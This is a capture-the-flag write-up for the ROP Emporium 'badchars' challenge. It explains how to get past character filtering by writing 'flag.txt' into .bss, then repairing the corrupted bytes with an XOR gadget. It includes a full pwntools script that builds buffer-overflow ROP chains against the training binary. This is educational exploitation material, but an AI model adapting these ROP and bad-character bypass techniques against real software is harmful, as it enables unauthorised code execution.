# ROP Emporium: badchars — Writeup

## Challenge Overview

The goal is to call `print_file("flag.txt")`, but the string `flag.txt` contains **bad characters** that get corrupted when written into the `.bss` section. This writeup walks through how to bypass that restriction using an **XOR gadget** to undo the corruption after the write.

---

## Step 1: Reconnaissance & Gadgets

After analyzing the binary, the following useful gadgets were found:

| Gadget | Address | Purpose |
|--------|---------|---------|
| `pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret` | `0x40069c` | Pop values into `r12`–`r15` |
| `mov qword ptr [r13], r12 ; ret` | `0x400634` | Write 8 bytes from `r12` into `[r13]` |
| `pop r14 ; pop r15 ; ret` | `0x4006a0` | Pop XOR key into `r14`, address into `r15` |
| `xor byte ptr [r15], r14b ; ret` | `0x400628` | XOR byte at `[r15]` with `r14b` |
| `pop rdi ; ret` | `0x4006a3` | Set first argument (RDI) for function calls |
| `ret` | `0x4004ee` | Stack alignment gadget |

**Key memory locations:**
- `.bss` writable region: `0x601038`
- `main()` function: `elf.symbols['main']`
- `print_file@plt`: `elf.plt['print_file']`

---

## Step 2: The Core Problem

The string we need is:
```
flag.txt
```

When we write this to the `.bss` section using the `mov [r13], r12` gadget, certain characters get **modified/corrupted** by the binary's internal checks. The bad characters identified are:

```python
block = ['a', 'x', 'g', '.']
```

So after writing `flag.txt` to `.bss`, it doesn't actually contain `flag.txt` anymore — it contains a mangled version. Calling `print_file` on corrupted data won't work.

---

## Step 3: The Breakthrough — XOR to the Rescue

The main challenge is that the flag string is modified in the `.bss` with bad characters, so we were stuck.We need to answer one question: **How to reverse the effect after writing it?**

Looking through the available gadgets, there's an interesting XOR instruction:

```asm
xor byte ptr [r15], r14b ; ret
```

This allows us to **XOR any single byte in memory** with a value we control (`r14b`).

### The Trick

If a bad character `c` gets transformed into `c'` when written to `.bss`, we can compute:

```
key = c' ^ c
```

Then use the XOR gadget with `r14b = key` and `r15 = address_of_c'` to recover the original character:

```
c' ^ key = c' ^ (c' ^ c) = c
```

In practice, the binary uses `0xeb` as the transformation key, so:
```python
keys[k] = ord(k) ^ 0xeb
```

---

## Step 4: Building the Exploit

### Phase 1: Write the (corrupted) string to `.bss`

```python
write_payload = flat(
    b"A"*40,          # padding to reach return address
    POP,              # pop r12, r13, r14, r15
    flag,             # r12 = "flag.txt" (will be corrupted on write)
    bss,              # r13 = destination address
    0,                # r14 = junk
    0,                # r15 = junk
    MOV,              # mov [r13], r12
    main              # return to main for next round
)
```

### Phase 2: Fix corrupted bytes one by one

A helper function iterates over each character of the string. If it finds a bad character, it sends a new ROP chain to XOR that specific byte back to its original value:

```python
def fixing_bad_char(ch, location, block, keys, p):
    pos = location
    for i in range(len(ch)):
        for j in range(len(block)):
            if ch[i] == block[j]:
                p.recvuntil(b"> ")
                payload = flat(
                    b'A'*40,
                    POP_r14_r15,
                    keys[block[j]],   # XOR key to reverse the corruption
                    pos,              # address of the corrupted byte
                    XOR,              # xor byte ptr [r15], r14b
                    main              # loop back to main
                )
                p.sendline(payload)
        pos += 1
```

### Phase 3: Call `print_file` with the fixed string

```python
exec_payload = flat(
    b"A"*40,
    POP_RDI,
    bss,                  # now contains clean "flag.txt"
    elf.plt['print_file'] # call print_file("flag.txt")
)
```

---

## Step 5: Full Exploit

```python
from pwn import *

binary = './badchars'
elf = context.binary = ELF(binary)
context.log_level = "debug"

# Gadgets
POP_RDI      = 0x00000000004006a3  # pop rdi ; ret
RET          = 0x00000000004004ee  # ret
MOV          = 0x0000000000400634  # mov qword ptr [r13], r12 ; ret
POP          = 0x000000000040069c  # pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
bss          = 0x0000000000601038  # .bss offset
POP_r14_r15  = 0x00000000004006a0  # pop r14 ; pop r15 ; ret
POP_r15      = 0x00000000004006a2  # pop r15 ; ret
XOR          = 0x0000000000400628  # xor byte ptr [r15], r14b ; ret
main         = elf.symbols['main']

# Data
flag = b"flag.txt"
bad  = 0xeb
block = ['a', 'x', 'g', '.']

def init(block):
    keys = {}
    for k in block:
        keys[k] = ord(k) ^ bad
    print(keys)
    return keys

def fixing_bad_char(ch, location, block, keys, p):
    pos = location
    for i in range(len(ch)):
        for j in range(len(block)):
            if ch[i] == block[j]:
                p.recvuntil(b"> ")
                payload = flat(
                    b'A'*40,
                    POP_r14_r15,
                    keys[block[j]],
                    pos,
                    XOR,
                    main
                )
                p.sendline(payload)
        pos += 1

# Step 1: Write corrupted string to .bss
write_payload = flat(
    b"A"*40,
    POP,
    flag,
    bss,
    0,
    0,
    MOV,
    main
)

# Step 3: Call print_file with fixed string
exec_payload = flat(
    b"A"*40,
    POP_RDI,
    bss,
    elf.plt['print_file']
)

p = process()

# Write to .bss
p.recvuntil(b"> ")
p.sendline(write_payload)

# Step 2: Fix bad characters via XOR
ch = "flag.txt"
keys = init(block)
fixing_bad_char(ch, bss, block, keys, p)

# Execute final payload
p.recvuntil(b"> ")
p.sendline(exec_payload)

p.interactive()
```

---

## Key Takeaway

> **When you can't write the right data directly, write the wrong data and fix it afterwards.**

The `.bss` write gadget was our only way to place a string in memory, but it came with a catch — bad characters got transformed. By chaining multiple ROP rounds and leveraging the `xor byte ptr [r15], r14b` gadget, we could surgically repair each corrupted byte before passing the clean string to `print_file`.

This is a classic example of **post-write memory patching** in ROP exploits: use what's available, accept the corruption, then undo it with arithmetic gadgets.

---
![Flag captured. 🚩](rop_badchars/assets/flag.png)

